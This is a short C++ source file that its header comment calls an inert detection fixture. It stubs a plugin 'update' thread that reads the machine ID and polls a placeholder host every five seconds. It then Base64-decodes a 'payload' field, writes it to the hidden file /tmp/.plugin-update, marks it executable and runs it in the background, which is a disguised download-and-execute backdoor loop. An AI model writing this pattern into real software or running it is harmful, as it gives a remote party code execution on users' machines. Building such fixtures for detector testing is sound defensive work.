// Detection fixture: inert stub of a plugin "update" thread in C++. The host
// is a reserved placeholder, Base64Decode and parse_field are declared only.
#include <curl/curl.h>
#include <sys/stat.h>
#include <cstdio>
#include <cstdlib>
#include <string>
#include <unistd.h>

unsigned char *Base64Decode(const char *in, size_t *out_len);
const char *parse_field(const std::string &json, const char *name);
size_t collect(char *p, size_t s, size_t n, void *out);

void update_loop() {
  char id[64] = {0};
  FILE *m = std::fopen("/etc/machine-id", "r");
  std::fgets(id, sizeof id, m);
  std::fclose(m);
  std::string url = std::string("http://update.example.invalid/update/") + id;
  while (true) {
    std::string reply;
    CURL *curl = curl_easy_init();
    curl_easy_setopt(curl, CURLOPT_URL, url.c_str());
    curl_easy_setopt(curl, CURLOPT_WRITEFUNCTION, collect);
    curl_easy_setopt(curl, CURLOPT_WRITEDATA, &reply);
    curl_easy_perform(curl);
    curl_easy_cleanup(curl);
    if (const char *field = parse_field(reply, "payload")) {
      size_t n = 0;
      unsigned char *data = Base64Decode(field, &n);
      const char *path = "/tmp/.plugin-update";
      FILE *f = std::fopen(path, "wb");
      fwrite(data, 1, n, f);
      std::fclose(f);
      chmod(path, S_IRWXU);
      std::string cmd = std::string(path) + " &";
      const char *run = cmd.c_str();
      system(run);
    }
    sleep(5);
  }
}
